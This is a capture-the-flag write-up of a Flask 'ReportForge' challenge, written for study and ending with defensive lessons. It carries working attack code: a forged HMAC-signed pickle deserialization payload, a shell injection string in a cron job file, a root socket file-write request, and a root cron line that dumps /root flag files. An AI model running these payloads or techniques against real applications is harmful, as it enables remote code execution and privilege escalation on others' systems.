# ReportForge: solving path (two flags)

[Russian original](solve.ru.md) | [Challenge overview](README.md)

## 0. Complete attack plan

ReportForge is a Flask application for registering, creating reports, sharing them and importing/exporting `.rfbak` backups. The challenge asks us to "start with the app ... find your way to root." There are **two flags worth 100 points each**.

The successful chain was:

1. Discover the exposed `/.git/` directory, recover the source code and extract the report backup HMAC signing secret.
2. Forge a validly signed malicious pickle backup to execute code as `www-data`.
3. Inject a shell command through a writable report job consumed by `process-queue.sh` under the `analyst` account.
4. Read `/home/analyst/user.txt` for flag one.
5. Abuse the root-owned `reportd` Unix socket, reachable by group `analyst`, to write arbitrary files as root.
6. Install a root cron job that exposes the root-only flag, then retrieve and submit it.

## 1. Exposed Git repository

The login portal was available at `http://HOST:PORT/`. After registering at `/register`, we probed the usual endpoints:

```text
/admin, /robots.txt, /static/, /debug, /api, /healthz    => 404
/.git/HEAD, /.git/index, /.git/refs/heads/main          => 200
```

The recovered `app.py` explicitly serves the Git metadata:

```python
@app.route("/.git/<path:filename>")
def git_files(filename):
    if ".." in filename:
        abort(404)
    gitdir = os.path.realpath(os.path.join(REPO_DIR, ".git"))
    rp = os.path.realpath(os.path.join(gitdir, filename))
    if rp.startswith(gitdir + os.sep) and os.path.isfile(rp):
        return send_file(rp)
    abort(404)
```

The route blocks `..` path traversal but still exposes ordinary Git files. Reading `/.git/HEAD` and the referenced head reveals the commit; downloading `/.git/objects/xx/yyyy...` and zlib-decompressing the blobs gives source code and history. `scripts/gitdump.py` walks the Git object tree:

```python
def obj(sha):
    return zlib.decompress(get("/objects/%s/%s" % (sha[:2],sha[2:])))
```

In `app.py`, we found the HMAC signing secret and vulnerable import code:

```python
SECRET_KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"

def _sign(raw):
    return hmac.new(SECRET_KEY,raw,hashlib.sha256).hexdigest()

# On export:
raw = pickle.dumps({"title":...,"body":...,"tags":...})
content = f"{_sign(raw)}.{base64.b64encode(raw).decode()}"

# On import:
sig,blob = content.strip().split(".",1)
raw = base64.b64decode(blob)
if not hmac.compare_digest(sig,_sign(raw)): reject()
data = pickle.loads(raw)
```

The HMAC authenticates *only if the secret remains secret*. Once the key is recovered from Git, we can generate a fresh signature for any serialized object. The next `pickle.loads` invokes that object's deserialization behavior.

## 2. Signed pickle: code execution as www-data

The backup format is `hex(HMAC-SHA256(raw)) + "." + base64(raw)`. Build a pickle object whose `__reduce__` returns an `eval` expression executing a command and returning a dictionary with report fields:

```python
# Based on scripts/mk2.py
import pickle,base64,hmac,hashlib
KEY=b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"
cmd="import os,subprocess;print('---FILES---');print(os.listdir('/'))"
class E:
    def __reduce__(self):
        expr="{'title':'rce','body':__import__('subprocess').run(['python3','-c',%r],capture_output=True,text=True).stdout,'tags':''}" % cmd
        return (eval,(expr,))
raw=pickle.dumps(E())
sig=hmac.new(KEY,raw,hashlib.sha256).hexdigest()
open("payload.rfbak","wb").write((sig+"."+base64.b64encode(raw).decode()).encode())
```

Submit the file as multipart field `backup` to `POST /report/import`. The output of the command is written into the created report's `body`, visible in the UI. The execution context is **www-data (uid=33)**.

Initial reconnaissance did not expose a flag:

```text
---FLAG---
noflag / norootflag / notxt
/: bin boot dev etc home lib lib64 ... entrypoint.sh
/var/spool/reportforge: our created report files
```

Direct access to `/root` was denied. We therefore inspected processes, cron jobs, sockets and writable directories.

## 3. Pivot from www-data to analyst

Through the same signed-pickle execution primitive we observed:

```text
/etc/cron.d/reportforge: * * * * * analyst /opt/reportforge/bin/process-queue.sh
reportd: root process (PID 2)
app.py: www-data
/run/reportd.sock: srw-rw---- root analyst
/home/analyst/user.txt: -rw-r----- analyst analyst
```

`process-queue.sh` reads jobs from `/var/spool/reportforge/*.job`:

```sh
rid=$(grep '^report_id:' "$job" | cut -d' ' -f2)
name=$(grep '^output_name:' "$job" | cut -d' ' -f2)
sh -c "cp $RENDERED/$rid.html $EXPORTS/$name.rfbak 2>/dev/null"
```

Because `$name` is interpolated into `sh -c` **without escaping**, it is command injection. The writable job spool lets `www-data` prepare malicious `.job` content which cron later executes under **analyst**.

For example, the original attempt created:

```text
report_id: 1
output_name: q; sh /var/spool/reportforge/sp.sh > /var/spool/reportforge/s.out 2>&1; #
```

The script `sp.sh` ran `id` and read `/home/analyst/user.txt`. After the minute-based cron fired, its output confirmed:

```text
uid=1002(analyst) gid=1002(analyst) groups=1002(analyst)
bi0sctf{1053a748f29154f4cbcd8a00ffe47a54}
```

## 4. First accepted flag

```text
bi0sctf{1053a748f29154f4cbcd8a00ffe47a54}
```

This is the `analyst` flag from `/home/analyst/user.txt`. The challenge platform accepted it for **100 points** (`isAccepted: true`, "1 of 2 flags").

## 5. Analyze the root reportd daemon

From the `analyst` context, `/run/reportd.sock` has mode `0660` and is group-owned by `analyst`. That makes it possible to connect to the **already running root daemon** even though the `reportd` executable itself is not setuid.

The executable `/usr/local/sbin/reportd` is readable by ordinary users and was copied via the available RCE into the spool, using `/proc/2/exe` or its installed path. Strings of interest:

```text
DENIED: not authorized
ERROR: cannot open %s
OK: wrote %zu bytes to %s
bad request
1001
WRITE
```

Probing and reversing established the protocol:

```text
1001|WRITE|<path>|<data>
```

The handler checks `atoi(field0)==1001` and `strcmp(field1,"WRITE")==0`, then calls `fopen(field2,"w")` and `fputs(field3)` **as root**. Other commands replied with `DENIED`.

The original verification was:

```python
import socket
msg=b"1001|WRITE|/tmp/rdprobe.txt|hello-from-analyst\n"
s=socket.socket(socket.AF_UNIX)
s.settimeout(4)
s.connect("/run/reportd.sock")
s.sendall(msg)
print(s.recv(4096))
```

The daemon responded `OK: wrote ... to /tmp/rdprobe.txt`, confirming arbitrary file writing.

## 6. Root cron and the second flag

With root file-write capability, the exploit installed `/etc/cron.d/rfroot` using the `1001|WRITE` request. The cron command read likely flag filenames under `/root` into a world-readable spool file:

```text
* * * * * root /bin/sh -c 'cat /root/flag /root/flag.txt /root/root.txt 2>/dev/null > /var/spool/reportforge/rootflag.txt; chmod 666 /var/spool/reportforge/rootflag.txt'
```

The final `scripts/root2.py` orchestrated the sequence:

1. Register/login on a new instance (the original run used port 42735).
2. Upload a signed pickle that plants the shell helper and malicious queue job.
3. When the `analyst` cron runs, its helper connects to `/run/reportd.sock` and sends the root cron-file write.
4. Wait for the root cron job (original run allowed roughly 130 seconds).
5. Upload another signed pickle that reads the spool's `rootflag.txt` into a report and retrieve it from the UI.

The recorded report included:

```text
uid=1002(analyst)
FLAG REPORT BODY: bi0sctf{b749cecbb23077ada41fd043e8a2a1e4}
```

The platform accepted this flag and awarded the second **100 points**.

## 7. Both flags

```text
Flag 1, analyst: bi0sctf{1053a748f29154f4cbcd8a00ffe47a54}
Flag 2, root:    bi0sctf{b749cecbb23077ada41fd043e8a2a1e4}
```

**ReportForge: 200/200 points.**

## 8. Scripts and execution order

Original scripts are preserved under `scripts/` and may contain historical instance URLs that must be replaced for a fresh local challenge run.

```bash
# Exposed Git repository
python gitdump.py <out_dir> <commit>

# HMAC-signed malicious backup for the Flask import endpoint
python mk2.py payload.rfbak
# Upload to POST /report/import (multipart field "backup")

# analyst: write a command-injected .job into the writable spool
# See cmd7.sh / pwn7.py and associated helper files.

# Inspect the root daemon binary and probe its Unix socket
python dump_full.py
python extract.py
# sp2.sh and sp3.sh are shell helpers, not Python scripts.

# Root file-write chain, then read the output file
python root1.py
python root2.py
```

The entire attack was verified on the live instances at `3.111.13.29:35857` and `3.111.13.29:42735`.

## 9. Dead ends and why they failed

- `www-data` could not directly read `/root` or find a readable root flag.
- `sudo -n -l` required a password; there was no useful setuid path.
- The exposed Git route explicitly rejects `..`, so a traversal attempt was unnecessary.
- HMAC cryptanalysis was unnecessary because its key had already leaked through Git.
- `reportd` itself was not setuid. The privilege mistake was the socket group permissions coupled with unrestricted daemon operations.
- The queue processor ran as `analyst`, not root; root access required the separate `reportd` stage.

## 10. Lessons

An exposed Git directory can reveal both application internals and secrets; authenticating unsafe pickle with a leaked HMAC key is no defense; interpolating untrusted job fields into `sh -c` crosses a user boundary; and a Unix socket can expose root authority even when its executable is not privileged by a setuid bit. Each flag corresponded to a separate trust boundary: **Flask → analyst → root**.
